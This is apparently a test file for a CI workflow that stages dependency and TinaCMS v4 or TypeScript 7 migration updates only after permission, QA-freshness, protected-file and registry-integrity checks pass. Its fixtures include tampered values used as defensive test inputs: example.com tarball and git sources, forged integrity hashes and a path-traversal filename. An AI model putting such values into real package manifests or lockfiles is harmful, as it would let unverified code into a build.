  assert.throws(() => selectLatestQaRun([qaRun({ created_at: stale })], pullRequest(), workflowId, main), /older than 72 hours/);
  assert.throws(() => assertFreshQaRun({ created_at: stale, updated_at: new Date(now).toISOString() }, now), /older than 72 hours/);
  assert.throws(() => assertFreshQaRun({ created_at: 'unverified' }, now), /unverifiable timestamp/);
  assert.throws(() => assertFreshQaRun({ created_at: new Date(now + 600000).toISOString() }, now), /unverifiable timestamp/);
  assert.equal(assertFreshQaRun({ created_at: stale, run_started_at: qaCreatedAt }, now), qaCreatedAt);
});

test('requires all expected compatibility and security steps to pass', () => {
  verifyQaJobs(qaJobs());
  const skipped = qaJobs();
  skipped[0].steps.at(-1).conclusion = 'skipped';
  assert.throws(() => verifyQaJobs(skipped), /every required/);
});

test('creates a staged commit with exact tree and both parents, then dispatches exact read-only QA', async () => {
  const api = mockRepository();
  const result = await stageUpdate(api, inputs);
  assert.equal(result.stagedSha, staged);
  assert.deepEqual(writes(api).map(call => call.path), [
    '/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches',
  ]);
  const [commit, ref, dispatch] = writes(api);
  assert.deepEqual(commit.body.parents, [previousStage, candidate]);
  assert.equal(commit.body.tree, candidateTree);
  assert.match(commit.body.message, /DALAYON_STAGE_APPROVAL_V1:/);
  assert.deepEqual(ref.body, { sha: staged, force: false });
  assert.deepEqual(dispatch.body, { ref: 'cms-updates', inputs: { expected_head_sha: staged } });
});

test('blocks staging changed registry artifacts without verified official integrity', async () => {
  const api = mockRepository();
  await assert.rejects(stageUpdate(api, inputs, undefined, undefined, undefined,
    (base, proposed) => verifyRoutineRegistryArtifacts(base, proposed, async (name, version) => ({
      name, version, dist: { tarball: tarball(name, version), integrity: 'sha512-' + 'B'.repeat(86) + '==' },
    }))), /differs from the official registry/);
  assert.deepEqual(writes(api), []);
});

test('creates the initial branch from the exact tested candidate tree with an approval receipt', async () => {
  const api = mockRepository({ previousStage: null });
  const result = await stageUpdate(api, inputs);
  assert.equal(result.stagedSha, staged);
  assert.deepEqual(writes(api).map(call => call.path), ['/git/commits', '/git/refs', '/actions/workflows/system-updates.yml/dispatches']);
  assert.deepEqual(writes(api)[0].body.parents, [candidate]);
  assert.deepEqual(writes(api)[1].body, { ref: 'refs/heads/cms-updates', sha: staged });
});

test('records a new approval when the current staging ref has no receipt', async () => {
  const api = mockRepository({ previousStage: candidate });
  const result = await stageUpdate(api, inputs);
  assert.equal(result.alreadyStaged, false);
  assert.deepEqual(writes(api).map(call => call.path), ['/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches']);
});

test('reuses an existing staged merge commit of the same candidate and approval when retrying QA', async () => {
  const api = mockRepository({ previousStageMatches: true, previousStageReceipt: true });
  const result = await stageUpdate(api, inputs);
  assert.equal(result.stagedSha, previousStage);
  assert.equal(result.alreadyStaged, true);
  assert.deepEqual(writes(api).map(call => call.path), ['/actions/workflows/system-updates.yml/dispatches']);
});

test('blocks a non-admin or failed candidate QA before any write', async () => {
  const access = mockRepository({ permission: 'write' });
  await assert.rejects(stageUpdate(access, inputs), /administrator/);
  assert.equal(writes(access).length, 0);
  const failed = mockRepository({ runs: [qaRun({ conclusion: 'failure' })] });
  await assert.rejects(stageUpdate(failed, inputs), /latest System Updates QA/);
  assert.equal(writes(failed).length, 0);
});

test('rejects a changed manifest script or special file type before any write', async () => {
  const script = mockRepository({ manifest: { ...manifest(), scripts: { build: 'exit 1' } } });
  await assert.rejects(stageUpdate(script, inputs), /beyond existing/);
  assert.equal(writes(script).length, 0);
  const symlink = mockRepository({ packageMode: '120000' });
  await assert.rejects(stageUpdate(symlink, inputs), /regular, non-executable/);
  assert.equal(writes(symlink).length, 0);
});

test('never updates refs when main, staging or the latest QA changes during review', async () => {
  for (const options of [{ mainAdvances: true }, { stagingAdvances: true }, { rerun: true }]) {
    const api = mockRepository(options);
    await assert.rejects(stageUpdate(api, inputs), /advanced|newer candidate QA/);
    assert.deepEqual(writes(api).map(call => call.path), ['/git/commits']);
  }
});

test('reports a partially completed stage if the read-only QA dispatch fails', async () => {
  const api = mockRepository({ dispatchFails: true });
  await assert.rejects(stageUpdate(api, inputs), /staging branch was updated.*QA dispatch failed/);
  assert.deepEqual(writes(api).map(call => call.path), [
    '/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches',
  ]);
});

function migrationEnvironment() {
  return { ...dispatchEnvironment(), CANDIDATE_TYPE: 'tinacms-v4', REVIEWED_MIGRATION: 'true',
    V4_CORE_PACKAGE: v4.packageName, EXPECTED_V4_VERSION: v4.version };
}

function mockMigration(options = {}) {
  return mockRepository({ pr: migrationPullRequest(), comparison: migrationComparison(), manifest: migrationManifest(), ...options });
}

test('requires a specifically reviewed stable v4 migration dispatch and same-repository migration PR', () => {
  assert.deepEqual(readStageInputs(migrationEnvironment()), migrationInputs);
  for (const change of [{ REVIEWED_MIGRATION: 'false' }, { V4_CORE_PACKAGE: 'some-other-package' },
    { EXPECTED_V4_VERSION: '4.0.0-beta.1' }, { EXPECTED_V4_VERSION: '3.15.4' }, { EXPECTED_V4_VERSION: '^4.0.0' }]) {
    assert.throws(() => readStageInputs({ ...migrationEnvironment(), ...change }), /review|official|stable/);
  }
  verifyPullRequest(migrationPullRequest(), migrationInputs, main);
  assert.throws(() => verifyPullRequest(migrationPullRequest(), inputs, main), /Dependabot/);
  assert.throws(() => verifyPullRequest(pullRequest(), migrationInputs, main), /human-authored/);
  assert.throws(() => verifyPullRequest({ ...migrationPullRequest(), head: { ...migrationPullRequest().head, ref: 'other/v4' } }, migrationInputs, main), /cms-migration/);
  assert.throws(() => verifyPullRequest({ ...migrationPullRequest(), head: { ...migrationPullRequest().head, repo: { full_name: 'outside/repo' } } }, migrationInputs, main), /same-repository/);
  assert.throws(() => verifyPullRequest({ ...migrationPullRequest(), base: { ...migrationPullRequest().base, sha: other } }, migrationInputs, main), /current main/);
});

test('keeps deployment, QA, real content, provider isolation and secrets outside migration scope', () => {
  assert.deepEqual(verifyComparison(migrationComparison(), migrationPullRequest(), main, false, true), migrationComparison().files);
  for (const filename of ['.github/workflows/system-updates.yml', 'scripts/qa-update.mjs', 'scripts/build-netlify.mjs',
    'netlify.toml', 'astro.editor.config.mjs', 'src/editor/cloud-preview-middleware.ts', 'src/editor/privacy-records.ts',
    'src/lib/update-preview.ts', 'src/content/site-pages/privacy-policy.json', 'tina/.env.ts',
    'tina/__generated__/client.ts', 'tina/../scripts/qa-update.mjs']) {
    const compare = migrationComparison();
    compare.files[3].filename = filename;
    assert.throws(() => verifyComparison(compare, migrationPullRequest(), main, false, true), /protected files/);
  }
  const renamed = migrationComparison();
  renamed.files[3] = { filename: 'tina/plugins/new.ts', status: 'renamed', previous_filename: 'scripts/qa-update.mjs' };
  assert.throws(() => verifyComparison(renamed, migrationPullRequest(), main, false, true), /protected files/);
  const schema = migrationComparison();
  schema.files[3] = { filename: 'tina/tina-lock.json', status: 'removed' };
  assert.throws(() => verifyComparison(schema, migrationPullRequest(), main, false, true), /schema lock changes/);
  assert.equal(verifyComparison(schema, migrationPullRequest(), main, true, true).length, 4);
});

test('requires exact one-core pins and restricts migration manifest changes', () => {
  const proposed = migrationManifest();
  verifyMigrationManifest(manifest(), proposed, v4);
  assert.throws(() => verifyMigrationManifest(manifest(), { ...proposed, scripts: { build: 'exit 1' } }, v4), /manifest scripts/);
  assert.throws(() => verifyMigrationManifest(manifest(), { ...proposed, devDependencies: { [v4.packageName]: '^4.0.0' } }, v4), /pin exactly one/);
  assert.throws(() => verifyMigrationManifest(manifest(), { ...proposed, devDependencies: { [v4.packageName]: 'git+https://example.com/repo' } }, v4), /registry versions/);
  assert.throws(() => verifyMigrationManifest(manifest(), { ...proposed, devDependencies: { ...proposed.devDependencies, tinacms: '3.15.4' } }, v4), /pin exactly one/);
  assert.throws(() => verifyMigrationManifest(manifest(), { ...proposed, devDependencies: { ...proposed.devDependencies, unknown: '1.0.0' } }, v4), /TinaCMS packages only/);
  assert.throws(() => verifyMigrationManifest(manifest(), { ...proposed, dependencies: null }, v4), /Invalid migration/);
});

test('official stable release must exist and exactly match the selected npm tarball and SHA512 lock resolution', async () => {
  const official = await verifyOfficialV4Release(v4, registryRelease().fetcher);
  const lock = lockfile(migrationManifest());
  verifyMigrationLock(migrationManifest(), lock, v4, official);
  await assert.rejects(verifyOfficialV4Release(v4, async () => new Response(null, { status: 404 })), /official stable/);
  for (const release of [{ version: '4.0.0-beta.1' }, { version: '4.0.1' }, { name: 'unknown' },
    { dist: { tarball: 'https://example.com/v4.tgz', integrity } }]) {
    await assert.rejects(verifyOfficialV4Release(v4, registryRelease(release).fetcher), /verified latest stable/);
  }
  for (const change of [{ version: '4.0.1' }, { resolved: 'https://example.com/v4.tgz' },
    { integrity: 'sha512-' + 'B'.repeat(86) + '==' }, { link: true }]) {
    const tampered = lockfile(migrationManifest());
    Object.assign(tampered.packages['node_modules/' + v4.packageName], change);
    assert.throws(() => verifyMigrationLock(migrationManifest(), tampered, v4, official), /registry packages|exact official/);
  }
  const transitive = lockfile(migrationManifest());
  transitive.packages['node_modules/some-package'] = { version: '1.0.0', resolved: 'git+https://example.com/repo', integrity };
  assert.throws(() => verifyMigrationLock(migrationManifest(), transitive, v4, official), /registry packages/);
  const rootMismatch = lockfile(migrationManifest());
  rootMismatch.packages[''].devDependencies = { [v4.packageName]: '4.0.1' };
  assert.throws(() => verifyMigrationLock(migrationManifest(), rootMismatch, v4, official), /does not match/);
});

test('ordinary Dependabot staging cannot upgrade v3 to v4 or introduce a new v4 core', async () => {
  const api = mockRepository({ manifest: manifest('^4.0.0') });
  await assert.rejects(stageUpdate(api, inputs), /explicit reviewed v4 migration/);
  assert.equal(writes(api).length, 0);
  assert.throws(() => verifyRoutineCoreUpdate(lockfile(manifest()), lockfile(migrationManifest())), /explicit reviewed/);
  const inconsistent = mockRepository({ manifest: manifest('^4.0.0'), lock: lockfile(manifest()) });
  await assert.rejects(stageUpdate(inconsistent, inputs), /direct TinaCMS core declaration/);
  assert.equal(writes(inconsistent).length, 0);
  verifyRoutineCoreUpdate(lockfile(manifest('4.0.0')), lockfile(manifest('4.1.0')));
  verifyRoutineCoreUpdate(lockfile(migrationManifest()), lockfile(migrationManifest()));
});

test('successfully stages only a verified, reviewed v4 candidate and exact staging QA', async () => {
  const api = mockMigration();
  const registry = registryRelease();
  const result = await stageUpdate(api, migrationInputs, registry.fetcher);
  assert.equal(result.stagedSha, staged);
  assert.equal(registry.queries.length, 2);
  assert.deepEqual(writes(api).map(call => call.path), ['/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches']);
  const [commit, ref, dispatch] = writes(api);
  assert.match(commit.body.message, /Reviewed core release: @tinacms\/tinacms@4\.0\.0/);
  assert.deepEqual(commit.body.parents, [previousStage, candidate]);
  assert.equal(commit.body.tree, candidateTree);
  assert.deepEqual(ref.body, { sha: staged, force: false });
  assert.deepEqual(dispatch.body, { ref: 'cms-updates', inputs: { expected_head_sha: staged } });
});

test('blocks unreviewed, unreleased, malicious, stale or unverified v4 candidates before any stage ref write', async () => {
  const noReview = mockMigration();
  await assert.rejects(stageUpdate(noReview, { ...migrationInputs, migration: { ...v4, reviewed: false } }), /Explicit review/);
  assert.equal(writes(noReview).length, 0);
  const missingRelease = mockMigration();
  await assert.rejects(stageUpdate(missingRelease, migrationInputs, async () => new Response(null, { status: 404 })), /official stable/);
  assert.equal(writes(missingRelease).length, 0);
  const protectedFiles = migrationComparison();
  protectedFiles.files[3].filename = '.github/workflows/system-updates.yml';
  const protectedApi = mockMigration({ comparison: protectedFiles });
  await assert.rejects(stageUpdate(protectedApi, migrationInputs, registryRelease().fetcher), /protected files/);
  assert.equal(writes(protectedApi).length, 0);
  const symlink = mockMigration({ packageMode: '120000' });
  await assert.rejects(stageUpdate(symlink, migrationInputs, registryRelease().fetcher), /regular, non-executable/);
  assert.equal(writes(symlink).length, 0);
  const failed = mockMigration({ runs: [qaRun({ head_branch: migrationBranch, conclusion: 'failure' })] });
  await assert.rejects(stageUpdate(failed, migrationInputs, registryRelease().fetcher), /latest System Updates QA/);
  assert.equal(writes(failed).length, 0);
  const stale = mockMigration({ mainAdvances: true });
  await assert.rejects(stageUpdate(stale, migrationInputs, registryRelease().fetcher), /Main advanced/);
  assert.deepEqual(writes(stale).map(call => call.path), ['/git/commits']);
  const changedRelease = mockMigration();
  let checks = 0;
  await assert.rejects(stageUpdate(changedRelease, migrationInputs, (...args) =>
    registryRelease(++checks > 1 ? { version: '4.0.1' } : {}).fetcher(...args)), /verified latest stable/);
  assert.deepEqual(writes(changedRelease).map(call => call.path), ['/git/commits']);
});

test('automatic TypeScript migration requires an explicit owner-reviewed exact SHA and no PR number', () => {
  const env = { ...dispatchEnvironment(), CANDIDATE_TYPE: 'typescript-7-auto', UPDATE_PR: '',
    EXPECTED_TYPESCRIPT_VERSION: typescriptVersion, REVIEWED_MIGRATION: 'true' };
  assert.deepEqual(readStageInputs(env), automaticInputs);
  assert.throws(() => readStageInputs({ ...env, UPDATE_PR: '17' }), /blank/);
  assert.throws(() => readStageInputs({ ...env, REVIEWED_MIGRATION: 'false' }), /Explicit review/);
});

test('a verified automated candidate may be staged without a pull request only after exact publication and QA proof', async () => {
  const api = mockRepository(typeScriptOptions({ automatic: true }));
  const observe = async () => ({ target: typescriptVersion, state: 'review', prepareAllowed: true, revision: 'f'.repeat(64) });
  const readPublication = async (_api, runId, attempt, mainSha) => {
    assert.equal(runId, preparationRun);
    assert.equal(attempt, 1);
    assert.equal(mainSha, main);
    return { ...automaticReceipt, headSha: candidate };
  };
  const result = await stageUpdate(api, automaticInputs, typeScriptRegistryRelease(), observe, readPublication);
  assert.equal(result.stagedSha, staged);
  assert.ok(!api.calls.some(call => call.path.startsWith('/pulls/')));
  const receipt = JSON.parse(writes(api)[0].body.message.split('DALAYON_STAGE_APPROVAL_V1: ')[1]);
  assert.equal(receipt.automatic, true);
  assert.equal(receipt.kind, 'typescript-7');
  assert.equal(receipt.pullRequest, undefined);
  assert.deepEqual(writes(api).map(call => call.path), ['/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches']);
  for (const [options, error] of [
    [{ automaticHead: other }, /missing, stale or changed/],
    [{ automaticParent: other }, /descend directly/],
    [{ automaticReceipt: { artifactDigest: 'x' } }, /receipt does not match/],
    [{ publicationFailed: true }, /publication job must pass/],
    [{ runs: [qaRun({ head_branch: automaticBranch, event: 'pull_request' })] }, /exact automatic candidate/],
    [{ runs: [qaRun({ head_branch: automaticBranch, event: 'workflow_dispatch', conclusion: 'failure' })] }, /exact automatic candidate/],
    [{ permission: 'write' }, /administrator/],
  ]) {
    const blocked = mockRepository(typeScriptOptions({ automatic: true, ...options }));
    await assert.rejects(stageUpdate(blocked, automaticInputs, typeScriptRegistryRelease(), observe, readPublication), error);
    assert.equal(writes(blocked).length, 0);
  }
  const forged = mockRepository(typeScriptOptions({ automatic: true }));
  await assert.rejects(stageUpdate(forged, automaticInputs, typeScriptRegistryRelease(), observe,
    async () => ({ ...automaticReceipt, headSha: other })), /publication artifact/);
  assert.equal(writes(forged).length, 0);
  let observations = 0;
  const stale = mockRepository(typeScriptOptions({ automatic: true }));
  await assert.rejects(stageUpdate(stale, automaticInputs, typeScriptRegistryRelease(), async () => ({
    ...await observe(), revision: (++observations === 1 ? 'f' : 'e').repeat(64),
  }), readPublication), /evidence changed/);
  assert.deepEqual(writes(stale).map(call => call.path), ['/git/commits']);
});
